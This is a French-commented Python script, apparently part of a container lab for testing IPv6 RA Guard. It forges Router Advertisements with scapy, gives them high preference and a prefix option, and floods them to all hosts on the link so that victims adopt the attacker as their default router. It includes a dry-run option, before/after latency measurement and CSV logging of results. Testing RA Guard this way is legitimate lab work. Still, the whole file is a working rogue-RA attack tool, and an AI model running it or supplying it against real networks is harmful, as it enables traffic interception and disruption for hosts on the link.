#!/usr/bin/env python3
"""
faux_ra.py — Faux Router Advertisement (Rogue RA)

Critère de réussite (CONTRAT.md §6) :
    une victime a une route par défaut vers l'attaquant
    (vérifiable CÔTÉ VICTIME avec : ip -6 route show default dev eth1)

Ce script fait de l'attaquant un "second routeur" sur le VLAN 10 : il envoie
des Router Advertisement périodiques, en se faisant passer pour un routeur
légitime, avec une préférence (prf) HAUTE pour maximiser les chances d'être
choisi comme route par défaut face au vrai routeur.

Étapes :
  1. récupérer l'adresse lien-local et la MAC de l'attaquant sur --iface -> detecter_adresse_locale
  2. construire un RA falsifié (prf=High, lifetime>0, option préfixe)       -> _construire_ra
  3. l'envoyer en boucle vers ff02::1 (tous les hôtes du lien)             -> _marteler_ra
  4. mesurer la latence avant/après (optionnel, --ping-cible)              -> mesurer_latence_ping
  5. noter les résultats dans le CSV commun                                -> log_resultat
  6. prévoir l'arrêt propre (Ctrl+C)                                       -> SIGINT/SIGTERM

Usage dans le conteneur attacker (root requis pour les sockets bruts) :

  sudo python3 faux_ra.py --iface eth1 --phase avant --essai 1 \
      --prefixe 2001:db8:10:10::/64 --duree 20 --intervalle 1

Vérification manuelle après coup, CÔTÉ VICTIME :
  ip -6 route show default dev eth1
"""

import ipaddress
import os
import signal
import subprocess
import sys
import threading
import time

# common.py vit dans attaques/, dossier voisin de filtrage/ : on l'ajoute au
# path, même principe que mesures/mesurer_cache_routeur.py.
sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "attaques"))
from common import base_arg_parser, log_resultat, mesurer_latence_ping  # noqa: E402

try:
    from scapy.all import (
        Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo, ICMPv6NDOptSrcLLAddr,
        get_if_hwaddr, sendp,
    )
except ImportError:
    sys.exit("[ERREUR] scapy n'est pas installé dans ce conteneur : pip install scapy")


def detecter_adresse_locale(iface):
    """Récupère l'adresse lien-local (fe80::...) déjà assignée à `iface`
    par le noyau, nécessaire comme adresse source du RA falsifié — un RA
    doit toujours provenir d'une adresse lien-local.
    """
    try:
        resultat = subprocess.run(
            ["ip", "-6", "-o", "addr", "show", "dev", iface, "scope", "link"],
            capture_output=True, text=True, timeout=5, check=True,
        )
        for ligne in resultat.stdout.splitlines():
            champs = ligne.split()
            if len(champs) >= 4 and "/" in champs[3]:
                return champs[3].split("/")[0]
    except Exception as e:
        print(f"[WARN] détection de l'adresse lien-local impossible : {e}")
    return None


class AttaqueFauxRA:
    """Regroupe l'état de l'attaque (compteurs, flag d'arrêt), même logique
    que attaques/na_spoof.py::AttaqueNASpoof.
    """

    def __init__(self, iface, prefixe, duree_vie, intervalle, dry_run):
        self.iface = iface
        self.prefixe = ipaddress.IPv6Network(prefixe)
        self.duree_vie = duree_vie
        self.intervalle = intervalle
        self.dry_run = dry_run
        self.mac_attaquant = get_if_hwaddr(iface)
        self.ip_locale = detecter_adresse_locale(iface) or "fe80::66"
        self.arret = threading.Event()
        self.ra_envoyes = 0

    def _construire_ra(self):
        """RA falsifié : préférence (prf) HAUTE pour l'emporter sur le RA
        légitime du vrai routeur en cas de choix côté victime, et lifetime
        > 0 pour être retenu comme route par défaut.
        """
        eth = Ether(src=self.mac_attaquant, dst="33:33:00:00:00:01")  # multicast all-nodes
        ip6 = IPv6(src=self.ip_locale, dst="ff02::1")
        ra = ICMPv6ND_RA(
            chlim=64, M=0, O=0, H=0, prf=1,  # prf=1 = High
            routerlifetime=self.duree_vie, reachabletime=0, retranstimer=0,
        )
        opt_prefixe = ICMPv6NDOptPrefixInfo(
            prefix=str(self.prefixe.network_address), prefixlen=self.prefixe.prefixlen,
            L=1, A=1, validlifetime=86400, preferredlifetime=14400,
        )
        opt_lladdr = ICMPv6NDOptSrcLLAddr(lladdr=self.mac_attaquant)
        return eth / ip6 / ra / opt_prefixe / opt_lladdr

    def _marteler_ra(self):
        while not self.arret.is_set():
            pkt = self._construire_ra()
            if self.dry_run:
                if self.ra_envoyes < 3:
                    print(f"[DRY-RUN] RA falsifié qui serait envoyé depuis {self.ip_locale} "
                          f"(prefixe={self.prefixe}, lifetime={self.duree_vie}s)")
            else:
                sendp(pkt, iface=self.iface, verbose=False)
            self.ra_envoyes += 1
            self.arret.wait(self.intervalle)

    def executer(self, duree_s):
        t = threading.Thread(target=self._marteler_ra, daemon=True)
        t.start()
        print(f"[*] Faux RA en cours sur {self.iface} (src={self.ip_locale}, "
              f"prefixe={self.prefixe}, lifetime={self.duree_vie}s) pendant {duree_s:.0f}s...")
        print("    Ctrl+C pour arrêter proprement avant la fin.")

        def gerer_signal(signum, frame):
            print("\n[!] Arrêt demandé, fin propre de l'attaque...")
            self.arret.set()

        signal.signal(signal.SIGINT, gerer_signal)
        signal.signal(signal.SIGTERM, gerer_signal)

        fin = time.time() + duree_s
        while time.time() < fin and not self.arret.is_set():
            time.sleep(0.5)
        self.arret.set()
        time.sleep(0.5)  # laisser le thread se terminer


def main():
    parser = base_arg_parser(
        "Faux Router Advertisement (rogue RA) pour tester le RA Guard."
    )
    parser.add_argument("--prefixe", default="2001:db8:10:10::/64",
                         help="Préfixe annoncé dans le RA falsifié (défaut : celui du VLAN 10).")
    parser.add_argument("--duree-vie", type=int, default=1800,
                         help="Router Lifetime annoncé en secondes (défaut : 1800).")
    parser.add_argument("--intervalle", type=float, default=1.0,
                         help="Intervalle entre deux RA falsifiés, en secondes (défaut : 1).")
    parser.add_argument("--ping-cible", default=None,
                         help="Adresse à pinguer avant/après pour observer un effet de latence (optionnel).")
    args = parser.parse_args()

    attaque = AttaqueFauxRA(
        iface=args.iface, prefixe=args.prefixe, duree_vie=args.duree_vie,
        intervalle=args.intervalle, dry_run=args.dry_run,
    )

    latence_avant = None
    if args.ping_cible and not args.dry_run:
        latence_avant = mesurer_latence_ping(args.ping_cible, args.iface, count=2)

    attaque.executer(args.duree)

    latence_apres = None
    if args.ping_cible and not args.dry_run:
        latence_apres = mesurer_latence_ping(args.ping_cible, args.iface, count=2)

    # L'attaquant ne peut pas lire la table de routage de la victime : succès
    # provisoire tant que des RA ont bien été envoyés. À confirmer/corriger
    # manuellement côté victime (même limitation que na_spoof.py / ns_flood.py).
    succes_provisoire = args.dry_run or attaque.ra_envoyes > 0
    commentaire = (
        f"ra_envoyes={attaque.ra_envoyes}, src={attaque.ip_locale}, "
        f"prefixe={attaque.prefixe}, lifetime={args.duree_vie}s. "
        f"Vérifier côté victime : ip -6 route show default dev eth1. "
        f"{args.commentaire}".strip()
    )

    log_resultat(
        attaque="faux_ra",
        phase=args.phase,
        essai=args.essai,
        succes=succes_provisoire,
        cache_voisins=None,
        latence_ms=latence_apres if latence_apres is not None else latence_avant,
        faux_positif=False,
        commentaire=commentaire,
    )

    print(f"\n[FIN] {attaque.ra_envoyes} RA falsifiés envoyés. succes_provisoire={succes_provisoire}")
    print("[RAPPEL] Vérifier CÔTÉ VICTIME : ip -6 route show default dev eth1")


if __name__ == "__main__":
    main()
